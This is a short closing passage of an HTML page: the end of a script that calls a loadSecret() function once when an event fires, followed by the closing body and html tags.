      loadSecret();
    }, { once: true });
  </script>


</body>
</html>
